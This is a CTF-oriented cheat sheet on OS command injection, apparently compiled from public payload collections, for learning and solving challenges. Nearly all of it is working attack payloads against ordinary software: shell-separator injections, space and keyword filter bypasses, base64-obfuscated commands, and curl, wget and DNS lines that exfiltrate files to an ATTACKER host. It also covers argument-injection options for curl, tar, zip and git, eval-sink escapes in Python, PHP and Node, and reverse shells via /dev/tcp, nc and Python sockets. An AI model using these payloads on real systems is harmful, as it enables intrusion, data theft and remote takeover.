---
title: OS command injection and filter bypasses
category: web
tags: [command injection, os command injection, rce, ping, nslookup, shell metacharacters, ${IFS}, space bypass, slash bypass, blacklist bypass, blind command injection, out-of-band, time-based, argument injection, curl, tar, find, wget, bash, sh, windows cmd, powershell, eval, python eval injection]
sources: [https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection, https://book.hacktricks.wiki/en/pentesting-web/command-injection.html, https://github.com/zernanvash/cheatsheet, https://portswigger.net/web-security/os-command-injection, https://gtfobins.github.io/, https://sonarsource.github.io/argument-injection-vectors/]
---
# OS command injection and filter bypasses

## Detecting command injection
**When you see:** "Ping a host", "DNS lookup", "check website", "convert file", "whois", diagnostic panels, filename processing; PHP `system/exec/shell_exec/passthru/popen/backticks`, Python `os.system`, `subprocess(..., shell=True)`, Node `child_process.exec`.
**Try:** Chain a second command with each separator and look for output, time delay, or callback.
```text
127.0.0.1; id          127.0.0.1 | id         127.0.0.1 || id       127.0.0.1 && id
127.0.0.1 & id         $(id)                  `id`                  127.0.0.1%0aid   (newline)
127.0.0.1; sleep 5     127.0.0.1 | ping -c 5 127.0.0.1        (blind timing)
"; id; "   '; id; '    (inside quoted arguments)
Windows: & whoami   | whoami   || whoami   %0a whoami
```
**Pitfalls:** If output is not shown, test with `sleep 5` and compare response time. `;` and `&&` may be blocked while newline `%0a` is not.
**Sources:** https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection

## Space bypasses
**When you see:** Space, `%20`, or `+` filtered.
**Try:**
```bash
cat${IFS}/flag.txt        cat$IFS$9/flag.txt       {cat,/flag.txt}
cat</flag.txt             cat%09/flag.txt  (tab)   X=$'cat\x20/flag.txt';$X
IFS=,;`cat<<<cat,/flag.txt`
```
**Pitfalls:** `${IFS}` followed by letters needs braces or `$9` terminator (`$IFS$9`). Brace expansion `{cat,/flag}` requires bash, not `sh`/dash (Debian/Ubuntu `/bin/sh` is dash: no brace expansion, no `$'..'`, no `<<<`).
**Sources:** https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection

## Keyword / character blacklist bypasses (cat, flag, /, quotes)
**When you see:** Words like `cat`, `flag`, `bash`, `/` blocked.
**Try:**
```bash
c'a't /fl''ag.txt        c"a"t /f"la"g.txt       c\at /fl\ag.txt      ca$@t /fla$()g.txt
/bin/c?t /f???.txt       /???/c?t /*/f*           cat /fla*            tac/more/less/head/tail/nl/rev/sort/od -c/xxd/base64/grep . /flag.txt
${PATH:0:1}              # "/" from PATH  ->  cat ${PATH:0:1}flag.txt
${HOME:0:1}              echo ${LS_COLORS:10:1}  # ";" on some systems
$(printf '\x2f')         $(echo Y2F0IC9mbGFnLnR4dA==|base64 -d)   bash<<<$(base64 -d<<<Y2F0IC9mbGFnLnR4dA==)
$(rev<<<'txt.galf/ tac') $(tr '[A-Z]' '[a-z]'<<<'CAT /FLAG.TXT')
a=fl;b=ag;cat /$a$b.txt
# reading without cat: while read l; do echo $l; done < /flag.txt ; echo $(</flag.txt)  ; source /flag.txt 2>&1
```
**Pitfalls:** Wildcards resolve on the server's filesystem - `ls /` first to learn the real flag filename (`/flag-8f3a...txt`). If output only shows the first line or is truncated, base64 or `tr '\n' ' '` it.
**Sources:** https://github.com/zernanvash/cheatsheet (guides/Web Exploitation Playbook.md), https://book.hacktricks.wiki/en/linux-hardening/bypass-bash-restrictions/index.html

## Blind command injection: exfil by time, file write, or out-of-band
**When you see:** Command runs (time delay confirms) but nothing is returned.
**Try:**
```bash
# write output into the web root and fetch it
; cat /flag* > /var/www/html/static/o.txt
; cp /flag.txt /app/static/f.txt
# out-of-band (only if challenge server has egress)
; curl http://ATTACKER/$(cat /flag.txt | base64 -w0)
; wget --post-file=/flag.txt http://ATTACKER/
; nslookup $(cat /flag.txt | head -c 30 | xxd -p).ATTACKER-DNS
# time-based char extraction
; if [ $(cut -c1 /flag.txt) = C ]; then sleep 3; fi
```
**Pitfalls:** Write to a directory the web server serves and the process can write (`/tmp` is writable but usually not served). Use interactsh/Burp Collaborator only if rules permit external services.
**Sources:** https://portswigger.net/web-security/os-command-injection

## Argument injection (no shell metacharacters allowed)
**When you see:** Input passed as an argument array (no shell), but you control a value that starts with `-`: `curl <url>`, `tar`, `find`, `zip`, `git`, `wget`, `ssh`, `sendmail`, `psql`.
**Try:** Inject options that read/write files or execute commands.
```bash
curl:   -o /var/www/html/s.php http://ATTACKER/s.txt      |   -d @/flag.txt http://ATTACKER/   |  file:///flag.txt
wget:   --post-file=/flag.txt http://ATTACKER/            |   -O /var/www/html/s.php
tar:    --checkpoint=1 --checkpoint-action=exec=sh\ s.sh  (also via filenames when "tar cf x.tar *")
find:   x -exec cat /flag.txt ;
zip:    -TT 'sh -c id' -T      |   --unzip-command
git:    --upload-pack='touch /tmp/pwn'    |  -c core.sshCommand=...
sendmail (PHP mail 5th param): -X/var/www/html/s.php -OQueueDirectory=/tmp
```
**Pitfalls:** Use `--` awareness: if the program inserts `--` before your input, option injection fails. See the SonarSource argument injection vectors list for many binaries.
**Sources:** https://sonarsource.github.io/argument-injection-vectors/, https://gtfobins.github.io/

## Code injection in eval-style sinks (Python, PHP, Node, Ruby)
**When you see:** Calculator apps, "evaluate expression", `eval(`, `exec(`, `assert(` (PHP < 8), `preg_replace` with `/e`, Node `vm`/`eval`/`Function`, Ruby `eval`/`instance_eval`.
**Try:**
```python
# Python eval
__import__('os').popen('cat /flag*').read()
open('/flag.txt').read()
# Python with builtins removed: recover via object subclasses
().__class__.__base__.__subclasses__()   -> find os._wrap_close / subprocess.Popen
[c for c in ().__class__.__base__.__subclasses__() if c.__name__=='_wrap_close'][0].__init__.__globals__['system']('id')
# Python f-string/format injection (format string with object): "{0.__class__.__init__.__globals__}"  /  "{user.__init__.__globals__[app].config}"
```
```php
// PHP eval / assert
system('id');   ${system('id')}   phpinfo();    // check disable_functions
// disable_functions bypass ideas: proc_open, popen, pcntl_exec, mail()+LD_PRELOAD, FFI, imap_open
```
```js
// Node eval / vm (vm is NOT a sandbox)
require('child_process').execSync('cat /flag*').toString()
this.constructor.constructor('return process')().mainModule.require('child_process').execSync('id').toString()
```
**Pitfalls:** Python `eval` blocks statements (no `import x` - use `__import__`). Length-limited eval: use `eval(input())`-style indirection or pass code in another parameter (`eval(request.args.x)` equivalents). Jails with character blacklists: see misc pyjail notes (unicode identifiers like `ｅｘｅｃ` normalize to `exec`).
**Sources:** https://book.hacktricks.wiki/en/generic-methodologies-and-resources/python/bypass-python-sandboxes/index.html

## Getting a shell / stable access (only on the CTF's own box)
**When you see:** Confirmed RCE and the flag needs privilege escalation or exploration.
**Try:**
```bash
bash -c 'bash -i >& /dev/tcp/ATTACKER/4444 0>&1'
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc ATTACKER 4444 >/tmp/f
python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("ATTACKER",4444));[os.dup2(s.fileno(),f) for f in(0,1,2)];pty.spawn("sh")'
nc -lvnp 4444          # listener
# no egress: keep using the injection point, write a small webshell, or exfiltrate via HTTP response
```
**Pitfalls:** Many CTF containers block outbound traffic; a webshell or output redirection is more reliable. Next steps after RCE: `sudo -l`, SUID (`find / -perm -4000 2>/dev/null`), readable flag-reader binaries, env vars.
**Sources:** https://gtfobins.github.io/
